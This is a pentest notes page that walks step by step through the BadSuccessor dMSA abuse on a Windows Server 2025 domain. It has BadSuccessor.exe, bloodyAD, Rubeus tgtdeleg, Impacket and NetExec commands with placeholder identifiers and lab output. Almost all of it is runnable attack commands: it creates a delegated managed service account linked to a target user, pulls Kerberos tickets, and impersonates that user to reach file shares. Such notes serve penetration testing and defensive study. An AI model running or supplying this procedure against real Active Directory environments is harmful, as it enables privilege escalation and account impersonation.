# BadSuccessor dMSA abuse

## Enumerate an eligible OU

On the observed Windows Server 2025 domain controller, `BadSuccessor.exe find` listed organizational units where the current user had `GenericWrite`, `GenericAll`, and `CreateChild`. The dMSA holder OU with `CreateChild` was the useful result. Hacknetics also documents the [NetExec `badsuccessor` enumeration module](../tool-guides/netexec.md).

```cmd
BadSuccessor.exe find
```

Relevant lines from the observed output are shown below with lab identifiers replaced by placeholders:

```text
[*] OUs you have write access to:
    -> OU=DMSAHolder,DC=example,DC=local
       Privileges: GenericWrite, GenericAll, CreateChild
```

Identify the account to link to the new dMSA. In the observed path, `Get-DomainUser` supplied the target's distinguished name:

```powershell
Get-DomainUser -Identity TARGET_USER
```

```text
distinguishedname : CN=TARGET_USER,OU=ServiceAccounts,DC=example,DC=local
```

## Create a linked dMSA

The observed `BadSuccessor.exe escalate` invocation created a dMSA under the writable OU and linked it to the target user. Its output showed `msDS-ManagedAccountPrecededByLink` set to the target, `msDS-DelegatedMSAState` set to `2`, and `msDS-GroupMSAMembership` set to the current user.

```cmd
BadSuccessor.exe escalate -targetOU "OU=DMSAHolder,DC=example,DC=local" -dmsa NEW_DMSA -targetUser "CN=TARGET_USER,OU=ServiceAccounts,DC=example,DC=local" -dnshostname NEW_DMSA.example.local -user CURRENT_USER -dc-ip DC_IP
```

The useful confirmation was the created object and its link to the target:

```text
[*] Creating dMSA object...
    -> msDS-ManagedAccountPrecededByLink = CN=TARGET_USER,OU=ServiceAccounts,DC=example,DC=local
    -> msDS-DelegatedMSAState = 2
[+] Privileges Obtained.
    -> msDS-GroupMSAMembership = CURRENT_USER
[+] Created dMSA 'NEW_DMSA' in 'OU=DMSAHolder,DC=example,DC=local', linked to 'CN=TARGET_USER,OU=ServiceAccounts,DC=example,DC=local'
```

## Obtain and use a dMSA ticket

A separate observed invocation used `bloodyAD add badSuccessor` with the current user's Kerberos cache. It created another linked dMSA and wrote a TGT cache for that dMSA. The current user's ticket came from Rubeus `tgtdeleg`, followed by Base64 decoding and Impacket ticket conversion:

```text
forge_net_Rubeus -args "tgtdeleg /nowrap" -version 4.7_Any -execution inline_assembly
```

```bash
base64 -d CURRENT_USER.b64 > CURRENT_USER.kirbi
impacket-ticketConverter CURRENT_USER.kirbi CURRENT_USER.ccache

bloodyAD -k ccache=/path/to/CURRENT_USER.ccache -u CURRENT_USER --dc-ip DC_IP --host DC_FQDN -d DOMAIN add badSuccessor NEW_DMSA -t "CN=TARGET_USER,OU=ServiceAccounts,DC=example,DC=local" --ou "OU=DMSAHolder,DC=example,DC=local"
```

```text
[+] Creating DMSA NEW_DMSA$ in OU=DMSAHolder,DC=example,DC=local
[+] Impersonating: CN=TARGET_USER,OU=ServiceAccounts,DC=example,DC=local
[+] dMSA TGT stored in ccache file NEW_DMSA_OW.ccache
dMSA current keys found in TGS:
dMSA previous keys found in TGS (including keys of preceding managed accounts):
```

Export the saved cache and verify the resulting identity and share access:

```bash
export KRB5CCNAME=/path/to/NEW_DMSA_OW.ccache
nxc smb DC_FQDN -k --use-kcache --shares
```

```text
[+] DOMAIN\NEW_DMSA$ from ccache
Share          Permissions
BACKUP_SHARE   READ
```

---

**Reference:** [BadSuccessor](https://github.com/ibaiC/BadSuccessor)
